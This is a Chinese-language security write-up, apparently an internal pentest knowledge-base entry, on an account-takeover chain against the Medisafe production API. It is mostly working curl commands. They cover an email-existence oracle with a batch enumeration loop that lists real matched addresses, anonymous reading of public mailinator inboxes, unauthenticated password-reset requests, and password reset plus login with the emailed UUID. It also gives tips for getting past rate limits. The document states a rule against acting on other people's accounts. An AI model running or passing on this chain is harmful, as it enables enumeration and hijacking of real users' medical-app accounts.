# Medisafe：v3 邮箱存在性 oracle + 公开临时邮箱 + 零校验 legacy 重置 → 账号接管暴露面

> 归类 auth-bypass（暴露面链）；其中"改密→登录"能力见 KB 830。
> 实测环境：Windows 执行机 curl.exe 8.x，`-k --noproxy "*"`，平台出口直连。

## 0. 链路结构

```
[任意自控账号 Bearer]
  └─ POST /api/v3/user/{self}/credentials/email   → 409/200 判定邮箱是否属于他人（0B 空体）
       └─ 目标邮箱在公开可读临时邮箱域（mailinator 等）
            └─ GET /api/v2/domains/public/inboxes/{localpart}          ← 零凭据读全部邮件
                 └─ GET .../messages/{msg_id}                          ← 零凭据读完整正文
       └─ 匿名 GET sync/api/1.0/user/password/reset/request?account=   ← 无验证码无频控
            └─ 重置信落入同一公开收件箱 → 取 resetpassword?id=<UUID>
                 └─ POST sync/api/1.0/user/password/reset (form id+password)  ← 零校验
                      └─ POST api/v3/auth/login → UserDto（含 phone）
```

## 1. 前置条件

1. 三个域 HTTPS 可达：
   - `api.medisafeproject.com`（v3，Spring 风格）
   - `www.mailinator.com`（公开收件箱 API）
   - `sync.medisafeproject.com`（legacy `/api/1.0`）
   本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`，python 设 `trust_env=False`，否则易拿到代理拦截页造成误判。
2. 一个**任意**已注册的 Medisafe 生产账号（可匿名自注册，见 KB 853 / 939），用于拿 v3 accessToken。
3. 目标邮箱域属于**无需登录即可读信**的临时邮箱域：`mailinator.com` / `maildrop.cc` / `yopmail.com` / `guerrillamail.*` / `10minutemail.*` 等。
4. 红线：只做到"证明暴露面"。**不要**对非自控账号执行改密、登录或改属性。

## 2. 第 0 步：取自控账号的 v3 Bearer

```bash
INST=<UUIDv4>          # 与后续请求同一值
printf '%s' '{"account":"<自控邮箱>","password":"<自控口令>",
"installation":{"installationId":"'"$INST"'","deviceModel":"Pixel 7",
"applicationVersion":9521,"os":{"name":"Android","version":"13"}},"loginToken":""}' | gzip -c > b.gz

curl -sS --noproxy '*' -X POST 'https://api.medisafeproject.com/api/v3/auth/login' \
  -H 'Content-Type: application/json' -H 'Content-Encoding: gzip' \
  -H "Installation-Id: $INST" --data-binary @b.gz
# → 200 {"user":{"id":<SELF_ID>,...},"token":{"accessToken":"...","refreshToken":"..."}}
```

要点：body 必须 gzip，`Content-Encoding: gzip` 必带，`installation.installationId` 必须是 UUID v1–5。

## 3. 第 1 步：邮箱存在性 oracle（核心，已实测）

```bash
SELF_ID=<自控 user.id>; TOKEN=<accessToken>; INST=<同上 UUIDv4>

curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -X POST "https://api.medisafeproject.com/api/v3/user/$SELF_ID/credentials/email" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -H "Installation-Id: $INST" \
  -H "X-Operation-Execution-Timestamp: $(date +%s%3N)" \
  --data '{"email":"bob@mailinator.com"}'
```

判读（响应体恒为 0B，只有状态码）：

| 状态码 | 含义 |
|---|---|
| `409` | 该邮箱属于**另一个** Medisafe 账号（真实注册） |
| `200` | 未注册，**或**就是你自己的邮箱（两者不可区分） |

必须每轮带四向对照，否则结论不可信：

```bash
# 本人邮箱   → 200
# 目标邮箱   → 409
# 随机不存在 → 200
# 与目标仅差 1 字符的近似邮箱 → 200（证明无模糊匹配）
```

> 该端点是"改邮箱"写接口。409 时服务端拒绝、未落库；但仍只应在自控账号上调用，不要拿它去尝试把他人邮箱改到自己名下（会被 409 挡）。

批量枚举（实测 40 发 / 15s 间隔 / 零 429）：

```bash
for e in $(cat localparts.txt); do
  code=$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code}' -X POST \
    "https://api.medisafeproject.com/api/v3/user/$SELF_ID/credentials/email" \
    -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    -H "Installation-Id: $INST" \
    -H "X-Operation-Execution-Timestamp: $(date +%s%3N)" \
    --data "{\"email\":\"$e@mailinator.com\"}")
  [ "$code" = "409" ] && echo "HIT $e@mailinator.com"
  sleep 15
done
```

实测命中（4/40）：`bob@` `test@` `medfriend@` `mail@mailinator.com`；其余 36 个（含 8 个随机负控）全 200。

## 4. 第 2 步：匿名读取公开收件箱（零凭据，已实测）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 列邮件
curl -sS --noproxy '*' -A "$UA" \
  'https://www.mailinator.com/api/v2/domains/public/inboxes/bob'
# → 200 {"msgs":[{"id":"bob-1794072545-0134885697013","fromfull":"info@medisafe.com",
#                 "subject":"Bob, are you trying to create a new account?",
#                 "to":"bob@mailinator.com","time":1794072545000,...}]}

# 读单封完整正文
curl -sS --noproxy '*' -A "$UA" \
  'https://www.mailinator.com/api/v2/domains/public/inboxes/bob/messages/bob-1794072545-0134885697013'
# → 200，完整发件人 / amazonses 投递记录 / DKIM 头 / 正文
```

细节：
- inbox 名 = 邮箱 local-part，小写。
- 只有 `domains/public` 这条路径无需认证；私有域需登录，不适用。
- 无需 Cookie / token / 任何头，浏览器 UA 即可。

## 5. 第 3 步：匿名触发重置信

```bash
curl -sS --noproxy '*' -A 'okhttp/4.12.0' \
  'https://sync.medisafeproject.com/api/1.0/user/password/reset/request?account=bob@mailinator.com'
# → 200 {"resultCode":1}
```

无认证、无验证码、无速率限制（详见 KB 830）。

## 6. 第 4 步：从公开收件箱取 reset id

重新拉第 2 步的 inbox，找最新一封 Medisafe 邮件，正文链接形如：

```
https://<reset-host>/resetpassword?id=<UUID>
```

取出 `<UUID>`，即一次改密凭证。

## 7. 第 5 步：改密并登录（能力已在自控账号端到端复现，脚本见 KB 830）

```bash
curl -sS --noproxy '*' -X POST 'https://sync.medisafeproject.com/api/1.0/user/password/reset' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Content-Language: en-US' \
  --data 'id=<UUID>&password=<NEW>'
# → 200 {"resultCode":1}

# 随后 gzip 登录（见第 0 步），用新口令 → 200，返回 UserDto（含 phone）
```

判据：新口令 200 **且** 旧口令 401 `Wrong credentials`，才算真改。同一 id 二次使用返回 `{"resultCode":0}`（一次性）。

## 8. 判据汇总（缺一不算）

1. oracle：409 命中 + 四向对照齐全（本人 200 / 随机 200 / 近似 200）+ 响应体 0B。
2. 公开收件箱：零凭据 200，且能取到 message detail 的完整正文。
3. 重置触发：匿名 200 `{"resultCode":1}`。
4. 末端：新口令可登录、旧口令 401。

## 9. 失败常见原因 / 判读陷阱

| 现象 | 原因 |
|---|---|
| mailinator 突然 500 / 0B，或 Cloudflare `1015` | 读信出口被限速/被墙。换出口 IP 或退避 45s 以上。**不是机理不通**，别据此判否。 |
| oracle 全 200 | 目标确实未注册；或该账号已把邮箱改成别的（email 可变）；或 token/头不齐。 |
| oracle 401 / 400 | 缺 `Installation-Id` 或 `X-Operation-Execution-Timestamp`（毫秒）。 |
| 409 命中但读不到信 | 可能是 role account（如 `support@`），或该域不支持无凭据读信。 |
| reset 回 `resultCode:0` | id 已用过 / 过期 / 属于另一套库（staging id 打生产必回 0）。 |
| reset 400 | 用了 JSON body，或缺 `Content-Language: en-US`；必须 form-urlencoded。 |
| 登录 400/415 | body 未 gzip / 缺 `Content-Encoding: gzip` / installationId 不是 UUID。 |

## 10. 边界与定性

- **不是**"无凭据接管任意账号"：必须"目标邮箱落在公开可读临时邮箱域"+"能读到重置信"。
- 已验证的是暴露面链路的前三段（oracle、公开读信、匿名触发）；末端改密能力独立在自控账号上验证过。
- 已确认的 4 个 mailinator 地址只是样本，不能据此推断可批量接管。
- reset id 本身等同一次改密凭证，落盘/报告按凭据处理，用后即失效。